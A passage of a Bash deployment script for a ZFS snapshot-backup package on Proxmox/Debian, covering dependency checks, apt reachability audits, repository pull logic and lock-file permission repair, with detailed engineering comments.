APT_SOURCES_D=/etc/apt/sources.list.d
OS_RELEASE=/etc/os-release
CRON_SYS_FILES="/etc/crontab /etc/cron.d"

# url_status <url> -> the HTTP status of a HEAD request; "000" = no answer; empty = no curl/wget.
url_status() {
    local s
    if command -v curl >/dev/null 2>&1; then
        s="$(curl -s -o /dev/null -I -L --max-time 10 -w '%{http_code}' "$1" 2>/dev/null)"
        printf '%s' "${s:-000}"
    elif command -v wget >/dev/null 2>&1; then
        s="$(wget --spider -S -T 10 -t 1 "$1" 2>&1 | awk '/^ *HTTP\/[0-9.]+ [0-9]+/ { c = $2 } END { print c + 0 }')"
        [ "$s" = 0 ] && s=000
        printf '%s' "$s"
    fi
}

# #232: a package apt cannot fetch blocks the install, and the audit called it plain "missing".
# Old lists still name a candidate (buster: lists from 2023, the files 404 since the release
# moved to archive.debian.org), so the files themselves are asked for, not the lists.
audit_apt_reach() {
    # REV-20261218-B35 F5: severity per package. An optional one apt cannot fetch is a
    # degradation (the install warns and goes on). A required one MAY block: the install retries
    # (apt-get update, then the main-archive version on a 404), which a read-only audit cannot
    # run. REV-20261218-B35 F6 (design B35-F6-apt-no-block.md): never a BLOCK. The audit sees
    # today's lists only; apt-get update || true refreshes the live suites even when a dead one
    # fails, and a pool/ URL names no suite. A dead source is reported on its own, as found.
    [ -n "${MISSING_REQ// /}${MISSING_OPT// /}" ] || return 0
    command -v apt-get >/dev/null 2>&1 || return 0
    if ! command -v curl >/dev/null 2>&1 && ! command -v wget >/dev/null 2>&1; then
        log "  cannot ask whether apt can fetch:$MISSING_REQ$MISSING_OPT (no curl or wget on this host)"
        return 0
    fi
    local pkg sev uris u st gone none n other code newest age any404=0
    audit_apt_sources
    for pkg in $MISSING_REQ $MISSING_OPT; do
        sev=optional
        case " $MISSING_REQ " in *" $pkg "*) sev=required ;; esac
        # The install's own flags (apt_install_with_fallback): no recommended packages.
        if ! uris="$(LC_ALL=C apt-get install --print-uris -qq -y --no-install-recommends "$pkg" 2>&1)"; then
            u="$(printf '%s\n' "$uris" | grep -m1 '^E:')"
            if [ "$sev" = required ]; then
                warn_may "$pkg (required): apt has no candidate now -- $u"
            else
                warn "  $pkg (optional): apt has no candidate now -- the install goes on without it ($u)"
            fi
            continue
        fi
        gone=""; none=""; n=0; other=0
        while IFS= read -r u; do
            [ -n "$u" ] || continue
            # Debian 13 names its files mirror+file:... (a mirror list): no URL to ask (lab, 2026-12-18).
            case "$u" in http://*|https://*) ;; *) other=$((other + 1)); continue ;; esac
            n=$((n + 1))
            st="$(url_status "$u")"
            case "$st" in
                2??|3??) ;;
                404|410) gone="$gone$u"$'\n' ;;
                *)       none="$none $u ($st)" ;;
            esac
        done < <(printf '%s\n' "$uris" | sed -n "s/^'\([^']*\)'.*/\1/p")
        [ "$other" -eq 0 ] || log "  $pkg: $other file(s) come from a mirror list, not a URL -- not asked"
        [ -z "$none" ] || warn "  $pkg: apt's server did not answer for:$none -- whether it can be fetched is unknown"
        if [ -z "$gone" ]; then
            [ "$n" -eq 0 ] || [ -n "$none" ] || log "  apt can fetch all $n file(s) of $pkg"
            continue
        fi
        any404=1
        if [ "$sev" = optional ]; then
            warn "  $pkg (optional): apt cannot fetch $(printf '%s' "$gone" | grep -c .) of $n file(s) (404) -- the install goes on without it"
        else
            warn_may "$pkg (required): apt cannot fetch $(printf '%s' "$gone" | grep -c .) of $n file(s) now (404) -- the install retries with apt-get update and the main-archive version:"
        fi
        printf '%s' "$gone" | while IFS= read -r u; do warn "    $u"; done
    done
    [ "$any404" -eq 1 ] || return 0
    newest="$(find "$APT_LISTS_DIR" -maxdepth 1 -name '*Release' -printf '%T@\n' 2>/dev/null | sort -n | tail -1)"
    newest="${newest%.*}"
    if [ -n "$newest" ]; then
        age=$(( ($(date +%s) - newest) / 86400 ))
        [ "$age" -le 30 ] || warn "    the package lists are $age days old (no apt-get update since): they still name files the server no longer has"
    fi
    code="$(awk -F= '$1 == "VERSION_CODENAME" { gsub(/"/, "", $2); print $2 }' "$OS_RELEASE" 2>/dev/null)"
    if [ -n "$code" ] && [ "$(url_status "http://archive.debian.org/debian/dists/$code/Release")" = 200 ]; then
        warn "    Debian $code is end-of-life: its packages are on archive.debian.org. Point the Debian lines of"
        warn "    $APT_SOURCES at http://archive.debian.org/debian (security: http://archive.debian.org/debian-security),"
        warn "    run apt-get update, then check again. Nothing was changed."
    fi
}

# #232: a configured apt source that answers 404 (Proxmox's repositories of an old release).
# 401 (the enterprise repository without a subscription) is not reported: it exists.
audit_apt_sources() {
    local f uri suite seen=" " st
    for f in "$APT_SOURCES" "$APT_SOURCES_D"/*.list; do
        [ -f "$f" ] || continue
        while read -r uri suite; do
            case "$uri" in http://*|https://*) ;; *) continue ;; esac
            case "$seen" in *" $uri|$suite "*) continue ;; esac
            seen="$seen$uri|$suite "
            st="$(url_status "${uri%/}/dists/$suite/InRelease")"
            [ "$st" = 404 ] || continue
            st="$(url_status "${uri%/}/dists/$suite/Release")"
            [ "$st" = 404 ] || continue
            warn_found "apt source $uri $suite ($f) answers 404 -- apt-get update fails on it; remove it or point it elsewhere"
        done < <(sed -e 's/#.*//' -e 's/\[[^]]*\]//' "$f" | awk '$1 == "deb" { print $2, $3 }')
    done
}

# #235: Proxmox state the package did not make: a node directory left after a node was removed,
# and an enabled replication job whose target is no node of this cluster. Read only.
audit_pve_leftovers() {
    [ -d "$PVE_DIR/nodes" ] || return 0
    local me nodes="" d n j t
    me="$(hostname -s 2>/dev/null || hostname)"
    [ -r "$PVE_DIR/corosync.conf" ] && nodes="$(awk '/^[[:space:]]+name:[[:space:]]/ { print $2 }' "$PVE_DIR/corosync.conf")"
    [ -n "$nodes" ] || nodes="$me"
    for d in "$PVE_DIR"/nodes/*/; do
        [ -d "$d" ] || continue
        n="${d%/}"; n="${n##*/}"
        grep_q -xF -- "$n" <<<"$nodes" \
            || warn_found "$PVE_DIR/nodes/$n: no node of this cluster has that name (left after a node was removed?)"
    done
    command -v pvesr >/dev/null 2>&1 || return 0
    while read -r j t; do
        t="${t#local/}"
        grep_q -xF -- "$t" <<<"$nodes" \
            || warn_found "replication job $j (pvesr) targets '$t', which is no node of this cluster -- it fails at every run; pvesr disable $j or pvesr delete $j"
    done < <(pvesr list 2>/dev/null | awk 'NR > 1 && $NF == "yes" { print $1, $2 }')
}

# #234: the old snapshot scripts (v1.x) use the same automated_<tier>_ prefixes. Run beside the
# package, two sets make and prune one family, and a relation's keep prunes the old ones too.
# --move-old knew only $DIR; their cron lines are found wherever the scripts lie.
OLD_SET_RE='(^|[/[:space:]])(zfs-clone-all|zfs-prune-snapshots|zincrsend|zfs-snapshot-all)\.sh([[:space:]]|$)'
audit_old_set() {
    local hits f c p
    # shellcheck disable=SC2086
    hits="$( { crontab -u root -l 2>/dev/null
               for f in $CRON_SYS_FILES; do
                   if [ -d "$f" ]; then cat "$f"/* 2>/dev/null; elif [ -f "$f" ]; then cat "$f"; fi
               done; } | grep -v '^[[:space:]]*#' | grep -E "$OLD_SET_RE")"
    [ -n "$hits" ] || return 0
    warn_found "the old snapshot scripts (v1.x) still run from cron -- beside the package two sets make and prune the same automated_* snapshots; turn these lines off before the first relation:"
    printf '%s\n' "$hits" | while IFS= read -r f; do warn "    $f"; done
    command -v zfs >/dev/null 2>&1 || return 0
    while read -r c p; do
        warn "    $p* now: $c snapshot(s) -- a relation over them prunes them to its keep, the old ones too"
    done < <(zfs list -H -t snapshot -o name 2>/dev/null | sed -n 's/.*@\(automated_[a-z]*_\).*/\1/p' | sort | uniq -c)
}

# check_dep <command> <apt-package> <severity> <why>
check_dep() {
    local cmd="$1" pkg="$2" sev="$3" why="$4"

    if command -v "$cmd" >/dev/null 2>&1; then
        log "  [ok]      $cmd ($why)"
        return 0
    fi

    if [ "$CHECK_ONLY" -eq 1 ]; then
        case "$sev" in
            required) warn_fix "  [MISSING] $cmd (apt: $pkg) -- REQUIRED: $why" ;;
            *)        warn_fix "  [missing] $cmd (apt: $pkg) -- $why" ;;
        esac
        MISSING_OPTIONAL="$MISSING_OPTIONAL $cmd"
        # B35 (#232, F5): audit_apt_reach asks if apt can fetch them, keeping the severity.
        if [ "$sev" = required ]; then MISSING_REQ="$MISSING_REQ $pkg"; else MISSING_OPT="$MISSING_OPT $pkg"; fi
        return 1
    fi

    log "  [missing]  $cmd -- installing '$pkg' ($why)"
    apt_install_with_fallback "$pkg" >/dev/null 2>&1 || true

    if command -v "$cmd" >/dev/null 2>&1; then
        log "  [installed] $cmd${APT_FALLBACK:+ ($APT_FALLBACK from the main archive: the version its package list named was a 404)}"
        return 0
    fi

    case "$sev" in
        required)
            die "$cmd is REQUIRED and could not be installed from '$pkg' -- $why${APT_LAST_ERR:+ (apt: $APT_LAST_ERR)}"
            ;;
        compression)
            warn "$cmd could not be installed from '$pkg' -- $why${APT_LAST_ERR:+ (apt: $APT_LAST_ERR)}"
            MISSING_OPTIONAL="$MISSING_OPTIONAL $cmd"
            ;;
        *)
            warn "$cmd not available ('$pkg') -- $why${APT_LAST_ERR:+ (apt: $APT_LAST_ERR)}"
            MISSING_OPTIONAL="$MISSING_OPTIONAL $cmd"
            ;;
    esac
    return 1
}

check_dep git      git              required    "cloning and auto-updating this repo"
# Found live 2026-08-17 on a fresh Debian genericcloud VM: the image ships with
# NO cron at all, this table said "all dependencies present", and activation
# then died mid-flight on "could not read the live crontab". Everything this
# package orchestrates runs FROM cron -- its absence is as fatal as a missing
# zfs, it just fails later and more confusingly.
check_dep crontab  cron             required    "every generated job runs from cron; minimal/cloud images ship without it"
check_dep flock    util-linux       required    "single-instance locking in all send/prune scripts"
check_dep mbuffer  mbuffer          required    "snapsend.sh/snapget.sh refuse to start without it, even without -z"
check_dep hostname hostname         required    "validate_remote_host uses 'hostname -f' to refuse loopback replication"
check_dep md5sum   coreutils        required    "per-target bookmark tags (lib-zfs-snap.sh)"
check_dep awk      gawk             required    "snapshot list parsing"
# U11 (first install on Debian 10, 2026-11-18): `awk` was mawk 1.3.3, which does not know
# POSIX character classes. `[[:space:]]` matched nothing, profile_prune_ref_ids returned an
# empty list and gen-cron refused "[relation:X] has no 'tiers'" -- while this table said
# [ok], because it asked only whether an awk exists. The package uses the classes in awk
# everywhere, so a wrong answer there is silent elsewhere. Asked of the awk itself.
awk_posix_classes_ok() {
    [ "$(printf '\tk = v1\n' | awk '/^[[:space:]]*k[[:space:]]*=[[:space:]]*[[:alpha:]][[:digit:]]$/ { print "M" }' 2>/dev/null)" = M ]
}
if command -v awk >/dev/null 2>&1 && ! awk_posix_classes_ok; then
    if [ "$CHECK_ONLY" -eq 1 ]; then
        warn_fix "  [BROKEN]  awk ($(readlink -f "$(command -v awk)" 2>/dev/null)) does not match POSIX character classes ([[:space:]]) -- REQUIRED: gen-cron and the engines read every config and listing with them (apt: gawk)"
        MISSING_OPTIONAL="$MISSING_OPTIONAL awk-posix"
        MISSING_REQ="$MISSING_REQ gawk"
    else
        log "  [broken]  awk does not match POSIX character classes ([[:space:]]) -- installing 'gawk'"
        apt_install_with_fallback gawk >/dev/null 2>&1 || true
        # Debian's gawk takes the awk alternative at a higher priority than mawk; re-asked,
        # not assumed.
        awk_posix_classes_ok \
            || die "awk does not match POSIX character classes ([[:space:]]) and installing gawk did not change that (awk -> $(readlink -f "$(command -v awk)" 2>/dev/null)${APT_LAST_ERR:+, apt: $APT_LAST_ERR}) -- gen-cron would render relations without tiers. Install gawk and make it the awk alternative (update-alternatives --config awk), then re-run."
        log "  [installed] gawk -- awk now matches POSIX character classes (awk -> $(readlink -f "$(command -v awk)" 2>/dev/null))"
    fi
fi
# Owner 2026-10-26: browsing a copy (GUI: Przeglądaj) opens it in mc; without mc it falls
# back to a plain shell in the copy directory. Installed with the package, not required.
check_dep mc       mc               optional    "browsing a copy in the GUI (without it a plain shell)"
# First install on PVE 6.4 / Debian 10, 2026-11-18: browsing a Windows guest's copy refused
# "no NTFS driver" -- kernel 5.4 has no ntfs3 module, and nothing installed ntfs-3g, which
# tui/browse.sh falls back to. Installed with the package, not required.
check_dep ntfs-3g  ntfs-3g          optional    "browsing a Windows guest's copy (NTFS) in the GUI where the kernel has no ntfs3"
# REV-20261027-176: restore proves a mounted file system idle with fuser before an in-place
# restore, and refuses without it. Installed here; the refusal stays as the runtime guard.
check_dep fuser    psmisc           optional    "restore: proving a mounted file system idle (without it an in-place restore is refused)"
check_dep setfacl  acl              optional    "a delegated account reads its own relationship records (POSIX ACL; without it they stay root-only)"

# zstd is the DEFAULT compressor since 2026-07-22 -- it measured better than pigz
# on BOTH ratio and throughput (see the benchmark table in snapsend.sh's header).
# So on a fresh host a missing zstd breaks every ordinary '-z' cron line, which
# is why it is checked BEFORE pigz and treated as loud.
check_dep zstd     zstd             compression "DEFAULT compressor for -z/-Z"
check_dep pigz     pigz             compression "alternative compressor, selected with -g"

check_dep ssh      openssh-client   optional    "remote push/pull; local-only hosts do not need it"
check_dep mail     mailutils        optional    "notify-fail.sh / capacity + staleness alerting"
# First install, 2026-11-04: a default Proxmox VE has no sudo, and the guest-freeze
# grant (--allow-quiesce) is a sudoers rule. Installed here, in the phase every run
# (--join included) goes through, instead of first inside --commit-scope -- after
# the join and the replication grant, where a failed apt left a half-enrolled pair.
check_dep sudo     sudo             optional    "the guest-freeze grant (--allow-quiesce) is a sudoers rule"

# ------------------------------------------------------------------------------
log "Phase 1b: ZFS itself"
# ------------------------------------------------------------------------------
# Deliberately separate from the table: on a host without ZFS this is not a
# missing utility, it is the wrong host. Installing zfsutils-linux would give a
# working CLI with no pool support, which fails later and much less clearly.
if ! command -v zfs >/dev/null 2>&1 && [ "$CHECK_ONLY" -eq 0 ]; then
    warn "zfs command not found -- attempting zfsutils-linux (expected already present on Proxmox)"
    apt_install_with_fallback zfsutils-linux >/dev/null 2>&1 || true
fi
command -v zfs >/dev/null 2>&1 || die "zfs not available -- this package manages ZFS snapshots and cannot do anything on this host"

# A CLI that cannot reach the kernel module is the failure that actually bites:
# every script would run and report nothing rather than failing loudly.
if ! zfs list -H >/dev/null 2>&1; then
    die "the 'zfs' command exists but 'zfs list' fails -- kernel module not loaded, or no pools imported. Fix that before deploying backups here."
fi
log "  [ok]      zfs $(zfs version 2>/dev/null | head -1 | awk '{print $NF}') -- $(zpool list -H -o name 2>/dev/null | tr '\n' ' ')"

# ------------------------------------------------------------------------------
log "Phase 2: deploy the repo into $REPO_DIR"
# ------------------------------------------------------------------------------
if [ "$CHECK_ONLY" -eq 1 ]; then
    if [ -d "$REPO_DIR/.git" ]; then
        log "checkout present at $REPO_DIR ($(git -C "$REPO_DIR" rev-parse --short HEAD 2>/dev/null))"
        d=$(git -C "$REPO_DIR" status --porcelain 2>/dev/null)
        [ -n "$d" ] && warn "checkout has local modifications -- 'git pull --ff-only' will fail:
$d"
    else
        warn_fix "no git checkout at $REPO_DIR -- run $NOCHECK_HINT to create it"
    fi
else

mkdir -p "$(dirname "$REPO_DIR")"

if [ -d "$REPO_DIR/.git" ]; then
    # A HOLD STOPS THIS PULL, and until 2026-09-04 it did not -- which made
    # --rollback silently not roll back.
    #
    # update-control.sh honours the hold at its own front door: --self-update
    # reads it BEFORE touching git and returns. This phase never asked. So any
    # direct `deploy.sh` run pulled main into the checkout regardless, and the
    # hold was only NOTICED ~800 lines later, in phase 7, where it merely warns
    # -- long after the revision had moved.
    #
    # The expensive case is do_rollback, which is built out of exactly these
    # pieces: it resets the checkout to the recorded revision, writes the hold,
    # and then runs THIS script to regenerate the host's scripts at that
    # revision. Phase 2 pulled main straight back over the reset, inside the
    # same command. Measured on pve10, 2026-09-04:
    #
    #   >>> rolled back 8ee40ef7 -> bd23bcc8          (update-control says so)
    #   >>> Phase 2 ... already a git repo, pulling...
    #   Updating bd23bcc8..8e8cbe68                    (main had moved on)
    #
    # -- the host finished on a revision NEWER than the one it rolled back
    # from, while the hold file claimed it was parked at bd23bcc8. Both the
    # rollback and its own safety net reported success about a state that did
    # not exist.
    #
    # Held therefore means: deploy the checkout EXACTLY as it stands. That is
    # what an operator sets a hold for -- during a lab, a staged rollback, a
    # bisect. Deploying is still allowed (--rollback needs it); moving the
    # revision under the operator is not.
    # U47 (owner 2026-10-20: "po co pakietowi github poza upgrade? Może działać w sieci
    # bez internetu"): --unpair ENDS a relationship -- it needs no code update, and a
    # pull on a flaky link stopped delete-relation HALFWAY (sections and cron already
    # gone, record still active -- pve10 2026-09-25). The checkout is used as it stands.
    if [ "${PEER_UNPAIR:-0}" -eq 1 ]; then
        log "  --unpair: ending a relationship needs no code update -- NOT pulling ($(git -C "$REPO_DIR" rev-parse --short HEAD 2>/dev/null))"
    elif [ -e "$UPDATE_HOLD_FILE" ] || [ -L "$UPDATE_HOLD_FILE" ]; then
        warn "automatic updates are HELD ($(read_state_file "$UPDATE_HOLD_FILE" 2>/dev/null || echo 'reason unreadable')) -- NOT pulling"
        log "  deploying $REPO_DIR exactly as it stands ($(git -C "$REPO_DIR" rev-parse --short HEAD 2>/dev/null))"
        log "  lift the hold to follow main again: bash $0 --resume-updates"
    else
        log "$REPO_DIR is already a git repo, pulling..."
        git -C "$REPO_DIR" remote get-url origin 2>/dev/null | grep -qF "$REPO_URL" \
            || warn "existing repo's origin does not match $REPO_URL -- check manually"
        pull_or_adopt "$REPO_DIR" \
            || explain_pull_failure "$REPO_DIR"
    fi

elif [ -d "$REPO_DIR" ] && [ -n "$(ls -A "$REPO_DIR" 2>/dev/null)" ]; then
    log "$REPO_DIR exists with files but is not a git repo (plain scripts from an earlier manual copy?)"
    BACKUP_DIR="${REPO_DIR}.bak-preGit-$(date +%Y%m%d%H%M%S)"
    pregit_checkout "$REPO_DIR" "$REPO_URL" "$BACKUP_DIR"

else
    log "$REPO_DIR does not exist or is empty -- plain clone"
    git clone "$REPO_URL" "$REPO_DIR" || die "git clone failed"
fi

fi   # end of CHECK_ONLY guard for Part 2

# ------------------------------------------------------------------------------
log "Phase 2a: host settings ($SETTINGS_FILE)"
# ------------------------------------------------------------------------------
# settings_get (lib-cron.sh) has read this file since 2026-08-26 and no host had
# one, so its two keys existed only in the code looking for them. Owner
# direction, 2026-08-27: the file must exist and must document what a failed
# freeze now does.
#
# Written ONCE. Every line in it is commented, so a fresh file changes nothing
# about how this host behaves -- it is there to be edited. Never overwritten,
# because this runs from every deploy and an edited file is the point.
if [ "$CHECK_ONLY" -eq 1 ]; then
    if [ -r "$SETTINGS_FILE" ]; then
        log "settings present: $SETTINGS_FILE"
    else
        warn_fix "no $SETTINGS_FILE -- run $NOCHECK_HINT to write the documented default"
    fi
elif settings_write_default "$SETTINGS_FILE"; then
    log "wrote $SETTINGS_FILE (all keys commented -- built-in defaults in force)"
else
    if [ -e "$SETTINGS_FILE" ]; then
        log "$SETTINGS_FILE already exists -- left exactly as it is"
        # An unreadable settings file does not fail; settings_get falls back to
        # the built-in default silently, which is the one failure mode of this
        # file worth a warning.
        [ -r "$SETTINGS_FILE" ] || warn "$SETTINGS_FILE is not readable -- the delegated account will silently get built-in defaults instead of what it says"
    else
        warn "could not write $SETTINGS_FILE -- built-in defaults stay in force"
    fi
fi

# Overridable so the deploy tests can point it into a sandbox.
CMD_LINK="${ZFS_CMD_LINK:-/usr/local/bin/zfs-backup}"
# ------------------------------------------------------------------------------
log "Phase 2b: command link $CMD_LINK"
# ------------------------------------------------------------------------------
# Owner, 2026-10-08: "rob edit-config z dowiazaniem zfs-backup" -- `zfs-backup
# edit-config`, `zfs-backup status`, ... instead of the full path into the
# checkout. A symlink, so it always runs the checkout this deploy maintains;
# zfs-backup.sh resolves its own directory through it (readlink -f). Written
# from every deploy, so the hourly self-update brings it to every host. A FILE
# (not a link) at that path is somebody else's and is left alone.
if [ "$CHECK_ONLY" -eq 1 ]; then
    if [ "$(readlink "$CMD_LINK" 2>/dev/null)" = "$REPO_DIR/zfs-backup.sh" ]; then
        log "command link present: $CMD_LINK -> $REPO_DIR/zfs-backup.sh"
    else
        warn_fix "no command link $CMD_LINK -> $REPO_DIR/zfs-backup.sh -- run $NOCHECK_HINT to create it"
    fi
elif [ -e "$CMD_LINK" ] && [ ! -L "$CMD_LINK" ]; then
    warn "$CMD_LINK exists and is not a link -- left exactly as it is; the command is $REPO_DIR/zfs-backup.sh"
elif [ "$(readlink "$CMD_LINK" 2>/dev/null)" = "$REPO_DIR/zfs-backup.sh" ]; then
    log "command link already in place: $CMD_LINK -> $REPO_DIR/zfs-backup.sh"
elif mkdir -p "$(dirname "$CMD_LINK")" && ln -sfn "$REPO_DIR/zfs-backup.sh" "$CMD_LINK"; then
    log "command link: $CMD_LINK -> $REPO_DIR/zfs-backup.sh"
else
    warn "could not create $CMD_LINK -- the command is $REPO_DIR/zfs-backup.sh"
fi

# ------------------------------------------------------------------------------
log "Phase 3: verify the deployment"
# ------------------------------------------------------------------------------
# --check-only on a host that has no checkout yet (the first `install.sh --check`, #81,
# pve1 2026-12-03): Phase 2 already said so. Verify the files this deploy.sh runs from
# instead of stopping here -- the later phases, the alert-delivery verdict among them,
# still have something to say.
if [ "$CHECK_ONLY" -eq 1 ] && [ ! -d "$REPO_DIR" ]; then
    warn "no checkout at $REPO_DIR yet -- verifying the copy this deploy.sh runs from ($_DEPLOY_DIR)"
    cd "$_DEPLOY_DIR" || die "cannot cd into $_DEPLOY_DIR"
else
    cd "$REPO_DIR" || die "cannot cd into $REPO_DIR"
fi
log "HEAD: $(git log -1 --oneline 2>/dev/null || echo '(not a git checkout)')"

FAIL=0

# lib-zfs-snap.sh is not optional: snapsend/snapget/delsnaps/gen-cron all source
# it and exit immediately if it is missing. Check it FIRST, because without it
# every -V below would fail and the real cause would be buried in the noise.
if [ ! -r lib-zfs-snap.sh ]; then
    die "lib-zfs-snap.sh missing from the checkout -- snapsend/snapget/delsnaps/gen-cron all source it and refuse to start. The clone is incomplete."
fi
log "  lib-zfs-snap.sh present"

# All five executables the package ships, not just the original three: gen-cron.sh
# (crontab generator) and check-snap-age.sh (staleness monitor) are part of the
# package now and are just as easy to get wrong silently.
for f in snapsend.sh snapget.sh delsnaps.sh gen-cron.sh check-snap-age.sh; do
    if [ ! -e "$f" ]; then
        warn "$f is missing from the checkout"
        FAIL=1
        continue
    fi
    if [ ! -x "$f" ]; then
        warn "$f is not executable (fixing with chmod +x)"
        chmod +x "$f"
    fi
    # Syntax check before execution: a truncated or CRLF-mangled file can still
    # be executable, and the failure it produces later is far less obvious.
    bash -n "$f" 2>/dev/null || { warn "$f fails 'bash -n' -- corrupt or wrong line endings?"; FAIL=1; continue; }
    v=$(./"$f" -V 2>&1) || { warn "$f -V failed: $v"; FAIL=1; continue; }
    log "  $f -> $v"
done
[ "$FAIL" -eq 0 ] || warn "one or more scripts failed the smoke test -- investigate before relying on cron"

# Prove the compressor actually round-trips ON THIS HOST rather than trusting
# that the binary being present means it works. Cheap, and catches a broken or
# shimmed install before a real transfer does.
for c in zstd pigz; do
    command -v "$c" >/dev/null 2>&1 || continue
    case "$c" in
        zstd) probe="zstd -T0 -3 -c" ; unprobe="zstd -d -c" ;;
        pigz) probe="pigz -6"        ; unprobe="pigz -d"    ;;
    esac
    if [ "$(echo zfs-snapshot-all | $probe | $unprobe 2>/dev/null)" = "zfs-snapshot-all" ]; then
        log "  $c round-trip ok"
    else
        warn "$c is installed but failed a compress/decompress round-trip -- jobs using it will break"
        FAIL=1
    fi
done

# ------------------------------------------------------------------------------
log "Phase 4: notify-fail.sh (alert reporting)"
# ------------------------------------------------------------------------------
# Shared alerting state, deliberately OUTSIDE /root. /root is 0700, so a
# delegated non-root service account (phase 8) cannot reach
# anything under it -- not the queue, not the config, not the notify scripts.
# The tempting shortcut, opening /root/scripts to a group, is a privilege
# escalation: that directory holds scripts root executes from cron, so a
# service account able to write there could replace them. Hence a separate
# group-writable directory that contains only data.
ALERT_GROUP="zfsalert"
# DEFINED HERE, at top level, deliberately -- not inside the branch below.
#
# These two used to sit inside the `if CHECK_ONLY` arm, while
# cron_lock_files_repair is called from the `else` arm. So on every REAL
# deployment run the definition never executed and the call died with
# "command not found", printed into the middle of a long deploy log and
# carried on. Found 2026-08-20 by running deploy.sh --join for real on
# site-a pve2. No suite could catch it: the suites extract functions with
# sed, so the definition is always present for them.
#
# What it cost: the repair below is what fixes a 0644 lock file locking a
# delegated account out of its own crontab -- measured on THREE OF FOUR
# production hosts on 2026-08-07 -- and it had not run once since.
# A lock file is a SHARED object in a setgid directory: the directory makes it
# inherit the group, but the MODE comes from whoever creates it first -- and
# root usually does (deploy and activate-client take the ACCOUNT's lock as
# root). A 0644 file then locks the delegated account out of its own crontab
# permanently, not once. Measured 2026-08-07: three of four production hosts
# were in exactly that state and `gen-cron.sh --install` as the account failed
# on each.
#
# lib-cron.sh cannot fix this itself -- it runs as the unprivileged account and
# may not chmod a root-owned file. deploy.sh runs as root, so it is the
# component whose job this is. Identical treatment to alert-queue.log, for the
# identical reason.
#
# Nothing is created on spec here; locks appear when something takes one. This
# only repairs what already exists, and is cheap enough to run every time.
#
# EXCEPT the cross-account inventory lock (REV-20261206-B02 F2b, round 4): it is
# root's own 0644 file by design (lib-cron.sh cron_inv_lock_valid), every account
# opens it read-only, and lib-cron.sh never replaces a valid one because another
# process may hold it. Making it 0664 here made it invalid, and the provisioning
# that followed replaced the inode an installer could be holding. It is left as
# it is; lib-cron.sh's provisioning is the only thing that repairs it. The name
# is cron_inventory_lock_path's (lib-cron.sh), literal so the function stands alone.
cron_lock_files_repair() {   # <lock dir> <group>
    local dir="$1" grp="$2" lk
    [ -d "$dir" ] || return 0
    for lk in "$dir"/*.lock; do
        [ -f "$lk" ] || continue
        [ "${lk##*/}" != cron-inventory.lock ] || continue
        chgrp "$grp" "$lk" 2>/dev/null
        chmod 0664 "$lk" 2>/dev/null
    done
}

# The DIRECTORY being right says nothing about the files in it, and the files
# are what actually refuse a write. An audit that checked the container and not
# its contents passed three of four production hosts that could not install a
# crontab at all.
#
# The GROUP digit is the one second from the right -- read positionally, not by
# a fixed-width pattern, because a mode may print as 644 or 2664. Write is set
# in 2,3,6,7. REV-20260806-050 caught this exact confusion (owner digit vs
# group digit) once already.
cron_lock_files_audit() {   # <lock dir> <expected group>  -> 0 all usable, 1 not
    local dir="$1" grp="$2" lk m g og bad_grp="" bad_mode="" bad_inv=""
    [ -d "$dir" ] || return 0
    for lk in "$dir"/*.lock; do
        [ -f "$lk" ] || [ -L "$lk" ] || continue
        # The inventory lock has its own rule (root's own, one link, readable by all, writable
        # by nobody else) -- the group-write this audit wants elsewhere is what makes it invalid.
        if [ "${lk##*/}" = cron-inventory.lock ]; then
            cron_inv_lock_valid "$lk" \
                || bad_inv=" $(basename "$lk")($(stat -c '%a %U:%G links=%h' "$lk" 2>/dev/null))"
            continue
        fi
        [ -f "$lk" ] || continue
        # BOTH properties, because either one alone is worthless: a 0664 file
        # owned by group root is group-writable to a group the delegated
        # account is not in, and a file in the right group with 0644 is in a
        # group that cannot write it. The production invariant is shared group
        # AND group-write -- REV-20260807-062 caught this audit asserting only
        # the second half of what its own repair function guarantees.
        og="$(stat -c '%G' "$lk" 2>/dev/null)"
        [ "$og" = "$grp" ] || bad_grp="$bad_grp $(basename "$lk")(group=$og)"
        m="$(stat -c '%a' "$lk" 2>/dev/null)"
        g="${m%?}"; g="${g: -1}"
        case "$g" in
            2|3|6|7) ;;
            *) bad_mode="$bad_mode $(basename "$lk")($m)" ;;
        esac
    done
    [ -n "$bad_grp$bad_mode$bad_inv" ] || return 0
    [ -n "$bad_inv" ] && warn "  the cross-account inventory lock is NOT root's own 0644 single-link file:$bad_inv -- every delegated install refuses until root replaces it."
    # Named separately: "wrong group" and "not group-writable" have different
    # causes and the operator reads this to decide whether something else is
    # also misconfigured.
    [ -n "$bad_grp" ] && AUDIT_KIND=fix warn "  lock files in the WRONG GROUP (expected $grp):$bad_grp -- the delegated account is not in that group, so it cannot open them whatever the mode says."
    [ -n "$bad_mode" ] && AUDIT_KIND=fix warn "  lock files NOT group-writable:$bad_mode -- whichever identity did not create them cannot write that crontab at all."
    AUDIT_KIND=fix warn "  a run $NOCHECK_HINT repairs this."
    return 1
}

if [ "$CHECK_ONLY" -eq 1 ]; then
    getent group "$ALERT_GROUP" >/dev/null || warn_fix "  group $ALERT_GROUP missing -- a delegated account could not queue alerts"

    if [ -d "$ALERT_SHARED_DIR" ]; then
        log "  $ALERT_SHARED_DIR present ($(stat -c '%a %U:%G' "$ALERT_SHARED_DIR"))"
    else
        warn_fix "  $ALERT_SHARED_DIR missing -- alert queue would fall back to a root-only path"
    fi
    # REV-20260803-035: lib-cron.sh's lock directory needs the identical
    # treatment and for the identical reason -- root and the delegated account
    # both write managed crontabs, and a lock only two identities can each
    # reach is not a lock.
    if [ -d "$CRON_LOCK_DIR" ]; then
        log "  $CRON_LOCK_DIR present ($(stat -c '%a %U:%G' "$CRON_LOCK_DIR"))"
        cron_lock_files_audit "$CRON_LOCK_DIR" "$ALERT_GROUP"
    else
        warn_fix "  $CRON_LOCK_DIR missing -- lib-cron.sh would refuse every crontab write until this is created"
    fi
    # REV-20261206-B03: the inventory directory and its lock, by lib-cron's own rules.
    if [ -d "$CRON_INVENTORY_DIR" ]; then
        log "  $CRON_INVENTORY_DIR present ($(stat -c '%a %U:%G' "$CRON_INVENTORY_DIR"))"
        cron_inv_dir_safe || warn "  $CRON_ERR"
        cron_lock_files_audit "$CRON_INVENTORY_DIR" "$ALERT_GROUP"
    else
        warn_fix "  $CRON_INVENTORY_DIR missing -- a delegated account's install of a new job refuses until deploy.sh creates it"
    fi
else
    getent group "$ALERT_GROUP" >/dev/null || { groupadd --system "$ALERT_GROUP" && log "created group $ALERT_GROUP"; }
    mkdir -p "$ALERT_SHARED_DIR/notify-state"
